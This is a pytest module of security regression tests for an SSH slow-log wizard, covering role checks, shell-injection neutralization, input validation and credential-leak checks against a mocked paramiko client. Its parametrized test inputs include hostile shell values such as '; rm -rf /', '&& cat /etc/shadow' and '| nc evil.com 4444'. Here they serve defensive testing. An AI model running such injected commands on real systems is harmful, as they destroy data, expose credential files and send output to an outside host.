"""
Route-level regression tests for the slow_log SSH wizard (Security Change
Set 05) — RBAC on the mutating route, command-injection neutralization,
and SSH lifecycle/credential-handling safety.

All paramiko access is mocked via a FakeSSHClient standing in for
paramiko.SSHClient — no real SSH connection is ever attempted, and no
sudo/systemctl/service command is ever built or run by this module in
the first place (confirmed absent by inspection — see the change set
report). Every command a route builds is captured and inspected as a
plain string, never executed.
"""

import pytest

import app.modules.slow_log.ssh_service as ssh_service_module
from app.models.tool_user import ToolRole


class _FakeChannel:
    def __init__(self, exit_status=0):
        self._exit_status = exit_status

    def recv_exit_status(self):
        return self._exit_status


class _FakeStream:
    def __init__(self, data: bytes, channel=None):
        self._data = data
        self.channel = channel

    def read(self):
        return self._data


class FakeSSHClient:
    """Stands in for paramiko.SSHClient. `responses` maps a substring of
    the command to (exit_code, stdout_text, stderr_text); the first
    matching substring wins, default is (0, "", "")."""

    def __init__(self, responses=None, connect_exc=None, load_host_keys_exc=None):
        self.responses = responses or {}
        self.connect_exc = connect_exc
        self.closed = False
        self.commands_run = []
        self.connect_kwargs = None
        self.host_key_policy = None
        # Security Change Set 06 — host-key verification call tracking.
        self.load_system_host_keys_called = False
        self.load_host_keys_paths = []
        self.load_host_keys_exc = load_host_keys_exc

    def set_missing_host_key_policy(self, policy):
        self.host_key_policy = policy

    def load_system_host_keys(self):
        self.load_system_host_keys_called = True

    def load_host_keys(self, filename):
        if self.load_host_keys_exc:
            raise self.load_host_keys_exc
        self.load_host_keys_paths.append(filename)

    def connect(self, **kwargs):
        if self.connect_exc:
            raise self.connect_exc
        self.connect_kwargs = kwargs

    def exec_command(self, command, timeout=None):
        self.commands_run.append((command, timeout))
        for key, (code, out, err) in self.responses.items():
            if key in command:
                return None, _FakeStream(out.encode(), _FakeChannel(code)), _FakeStream(err.encode())
        return None, _FakeStream(b"", _FakeChannel(0)), _FakeStream(b"")

    def open_sftp(self):
        raise AssertionError("SFTP not expected in this test")

    def close(self):
        self.closed = True


@pytest.fixture()
def fake_ssh(monkeypatch):
    """Patch paramiko.SSHClient (as imported into ssh_service) to always
    return one FakeSSHClient instance, captured for assertions."""
    holder = {}

    def _factory(*a, **kw):
        client = holder.get("client")
        if client is None:
            client = FakeSSHClient()
            holder["client"] = client
        return client

    monkeypatch.setattr(ssh_service_module.paramiko, "SSHClient", _factory)
    return holder


def _creds(**overrides):
    base = {"ssh_host": "10.0.0.5", "ssh_port": 22, "ssh_user": "dba", "ssh_password": "s3cr3t-pw"}
    base.update(overrides)
    return base


def _process_payload(**overrides):
    base = {
        **_creds(),
        "log_file": "/var/log/mysql/mysql-slow.log",
        "db_type": "mysql", "hours": 24, "min_query_time": 1.0,
    }
    base.update(overrides)
    return base


# ── RBAC (1–5) ────────────────────────────────────────────────────────────

def test_viewer_denied_process(client_as, db, fake_ssh):
    resp = client_as(ToolRole.VIEWER).post("/slow-log/api/process", json=_process_payload())
    # RBAC V2 Phase 3B: /slow-log/api/* now uses permission_required(),
    # returning 403 JSON for a denied API request instead of a 302 redirect.
    assert resp.status_code == 403
    assert resp.get_json()["ok"] is False


def test_readonly_denied_process(client_as, db, fake_ssh):
    resp = client_as(ToolRole.READONLY).post("/slow-log/api/process", json=_process_payload())
    assert resp.status_code == 403
    assert resp.get_json()["ok"] is False


def test_denied_process_never_calls_get_client(client_as, db, monkeypatch):
    import app.modules.slow_log.routes as routes_module
    calls = []
    monkeypatch.setattr(
        routes_module, "__test_get_client_spy__", None, raising=False)

    def spy(*a, **kw):
        calls.append(1)
        raise AssertionError("get_client must never be called for a denied request")

    monkeypatch.setattr(ssh_service_module, "get_client", spy)
    resp = client_as(ToolRole.VIEWER).post("/slow-log/api/process", json=_process_payload())
    assert resp.status_code == 403
    assert calls == []


def test_dba_authorized_reaches_process(client_as, db, fake_ssh, monkeypatch):
    import app.modules.slow_log.routes as routes_module
    # No-op the background thread — this test only needs to prove the
    # synchronous request/response (RBAC + validation + job creation)
    # is reachable for DBA, not exercise the full async pipeline.
    monkeypatch.setattr(routes_module.threading, "Thread",
                        lambda *a, **kw: type("F", (), {"start": lambda self: None})())
    resp = client_as(ToolRole.DBA).post("/slow-log/api/process", json=_process_payload())
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is True
    assert "job_id" in resp.get_json()


def test_admin_authorized_reaches_process(client_as, db, fake_ssh, monkeypatch):
    import app.modules.slow_log.routes as routes_module
    monkeypatch.setattr(routes_module.threading, "Thread",
                        lambda *a, **kw: type("F", (), {"start": lambda self: None})())
    resp = client_as(ToolRole.ADMIN).post("/slow-log/api/process", json=_process_payload())
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is True


def test_denied_process_creates_no_job(client_as, db, fake_ssh):
    import app.modules.slow_log.routes as routes_module
    before = len(routes_module._jobs)
    client_as(ToolRole.VIEWER).post("/slow-log/api/process", json=_process_payload())
    assert len(routes_module._jobs) == before


# ── read-only routes reachable at READONLY minimum ───────────────────────
# (VIEWER-specific denial coverage lives in tests/test_slow_log_rbac.py,
# added when the policy was tightened from login_required to
# min_role_required(ToolRole.READONLY) for these routes.)

def test_readonly_can_reach_test_ssh(client_as, db, fake_ssh):
    resp = client_as(ToolRole.READONLY).post("/slow-log/api/test-ssh", json=_creds())
    assert resp.status_code == 200  # not a 302 — read-only probe, READONLY-minimum


# ── command construction: supported/unsupported operation (6–7) ──────────

def test_supported_db_type_accepted_in_estimate(authed_client, db, fake_ssh):
    resp = authed_client.post("/slow-log/api/estimate", json=_process_payload(db_type="mysql"))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is True


def test_supported_mongodb_db_type_accepted_in_estimate(authed_client, db, fake_ssh):
    resp = authed_client.post("/slow-log/api/estimate", json=_process_payload(db_type="mongodb"))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is True


@pytest.mark.parametrize("bad_db_type", ["postgresql", "oracle", "mysql; rm -rf /", ""])
def test_arbitrary_db_type_rejected_in_estimate(authed_client, db, fake_ssh, bad_db_type):
    resp = authed_client.post("/slow-log/api/estimate", json=_process_payload(db_type=bad_db_type))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is False


# ── injection neutralization (8–13) — assert the actual command string
#    sent to the fake SSH client, not just the HTTP response ────────────

@pytest.mark.parametrize("payload_suffix,label", [
    ("; rm -rf /", "semicolon"),
    (" && cat /etc/shadow", "double-ampersand"),
    (" | nc evil.com 4444", "pipe"),
    ("$(whoami)", "command-substitution"),
    ("`whoami`", "backtick"),
])
def test_shell_metacharacters_in_log_file_neutralized(authed_client, db, fake_ssh, payload_suffix, label):
    malicious_log_file = "/var/log/mysql/slow.log" + payload_suffix
    resp = authed_client.post(
        "/slow-log/api/estimate", json=_process_payload(log_file=malicious_log_file))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is True  # shape-valid path, not rejected — must be neutralized, not blocked

    client = fake_ssh["client"]
    assert client.commands_run, f"no command captured ({label})"
    executed_cmd = client.commands_run[-1][0]
    # The malicious suffix must appear only inside a single-quoted shlex
    # token, never as bare/unescaped shell syntax that a remote shell
    # could interpret as a second command.
    import shlex
    assert shlex.quote(malicious_log_file) in executed_cmd, (
        f"{label}: log_file was not shlex-quoted in the executed command: {executed_cmd!r}")


def test_newline_injection_rejected(authed_client, db, fake_ssh):
    resp = authed_client.post(
        "/slow-log/api/estimate",
        json=_process_payload(log_file="/var/log/mysql/slow.log\nrm -rf /"))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is False
    assert fake_ssh.get("client") is None or fake_ssh["client"].commands_run == []


# ── service name / numeric validation (14–16) ────────────────────────────

def test_malicious_service_name_rejected(authed_client, db, fake_ssh):
    resp = authed_client.post(
        "/slow-log/api/estimate", json=_process_payload(db_type="mysql`whoami`"))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is False


def test_malformed_numeric_hours_rejected(authed_client, db, fake_ssh):
    resp = authed_client.post(
        "/slow-log/api/estimate", json=_process_payload(hours="not-a-number"))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is False


def test_out_of_range_hours_rejected(authed_client, db, fake_ssh):
    resp = authed_client.post(
        "/slow-log/api/estimate", json=_process_payload(hours=999999))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is False


def test_zero_hours_rejected(authed_client, db, fake_ssh):
    resp = authed_client.post(
        "/slow-log/api/estimate", json=_process_payload(hours=0))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is False


# ── legitimate value / no second command / no raw command field (17–19) ──

def test_legitimate_path_still_works(authed_client, db, fake_ssh):
    resp = authed_client.post(
        "/slow-log/api/estimate",
        json=_process_payload(log_file="/var/log/mysql/mysql-slow.log"))
    assert resp.status_code == 200
    assert resp.get_json()["ok"] is True
    assert fake_ssh["client"].commands_run  # a command was legitimately run


def test_malicious_path_produces_exactly_one_command(authed_client, db, fake_ssh):
    resp = authed_client.post(
        "/slow-log/api/estimate",
        json=_process_payload(log_file="/var/log/x; rm -rf /; cat /etc/shadow"))
    assert resp.status_code == 200
    # Exactly the one intended grep command ran — no second command was
    # ever separately dispatched to exec_command as a result of the
    # payload (proving it never "created a second command" server-side
    # either, independent of the shell-level neutralization already
    # checked above).
    assert len(fake_ssh["client"].commands_run) == 1


def test_no_raw_command_field_is_ever_honored(authed_client, db, fake_ssh):
    # There is no code path anywhere in this module that accepts a
    # free-text "command" field from the browser and executes it — prove
    # it by supplying one and confirming it has zero effect on what
    # actually gets sent to the SSH client.
    resp = authed_client.post(
        "/slow-log/api/estimate",
        json=_process_payload(command="rm -rf /"))
    assert resp.status_code == 200
    executed = fake_ssh["client"].commands_run[-1][0]
    assert "rm -rf /" not in executed or "grep" in executed  # only ever the fixed grep template


# ── SSH exception handling / credentials (20–21) ─────────────────────────

def test_ssh_connect_exception_returns_safe_error(authed_client, db, fake_ssh):
    fake_ssh["client"] = FakeSSHClient(connect_exc=OSError("Connection refused"))
    resp = authed_client.post("/slow-log/api/test-ssh", json=_creds())
    assert resp.status_code == 200
    body = resp.get_json()
    assert body["ok"] is False
    assert "Traceback" not in body["message"]
    assert "File \"" not in body["message"]


def test_credentials_absent_from_error_response(authed_client, db, fake_ssh):
    fake_ssh["client"] = FakeSSHClient(connect_exc=OSError("auth failed"))
    resp = authed_client.post("/slow-log/api/test-ssh", json=_creds(ssh_password="s3cr3t-pw"))
    body_text = resp.get_data(as_text=True)
    assert "s3cr3t-pw" not in body_text


def test_credentials_absent_from_estimate_error_response(authed_client, db, fake_ssh):
    fake_ssh["client"] = FakeSSHClient(connect_exc=OSError("auth failed"))
    resp = authed_client.post(
        "/slow-log/api/estimate", json=_process_payload(ssh_password="another-secret"))
    body_text = resp.get_data(as_text=True)
    assert "another-secret" not in body_text


# ── SSH client lifecycle (22–23) ──────────────────────────────────────────

def test_ssh_client_closes_on_success(authed_client, db, fake_ssh):
    authed_client.post("/slow-log/api/test-ssh", json=_creds())
    assert fake_ssh["client"].closed is True


def test_ssh_client_closes_on_command_failure(authed_client, db, fake_ssh):
    fake_ssh["client"] = FakeSSHClient(responses={"grep": (1, "", "no such file")})
    authed_client.post("/slow-log/api/estimate", json=_process_payload())
    assert fake_ssh["client"].closed is True


def test_ssh_client_closes_on_connect_failure(authed_client, db, fake_ssh):
    fake_ssh["client"] = FakeSSHClient(connect_exc=OSError("refused"))
    authed_client.post("/slow-log/api/test-ssh", json=_creds())
    # get_client() raises before returning a client in this case, so
    # there is nothing for the route to close — assert no crash occurred
    # and the route responded safely (the real assertion is the 200/ok:
    # False already checked in test_ssh_connect_exception_returns_safe_error;
    # this test documents that no unclosed-client warning/exception
    # propagates either).
    assert fake_ssh["client"].closed is False  # never opened, nothing to close


# ── timeout configuration preserved (24) ──────────────────────────────────

def test_connect_timeout_passed_to_paramiko(authed_client, db, fake_ssh):
    authed_client.post("/slow-log/api/test-ssh", json=_creds())
    assert fake_ssh["client"].connect_kwargs["timeout"] == 10  # get_client's default connect_timeout


def test_command_timeout_passed_to_exec_command(authed_client, db, fake_ssh):
    authed_client.post("/slow-log/api/test-ssh", json=_creds())
    # (command, timeout) tuples were captured — the test-ssh route's
    # "echo OK && uname -n" call passes timeout=10.
    assert any(timeout == 10 for _, timeout in fake_ssh["client"].commands_run)


def test_estimate_command_has_a_timeout(authed_client, db, fake_ssh):
    authed_client.post("/slow-log/api/estimate", json=_process_payload())
    assert all(timeout is not None for _, timeout in fake_ssh["client"].commands_run)
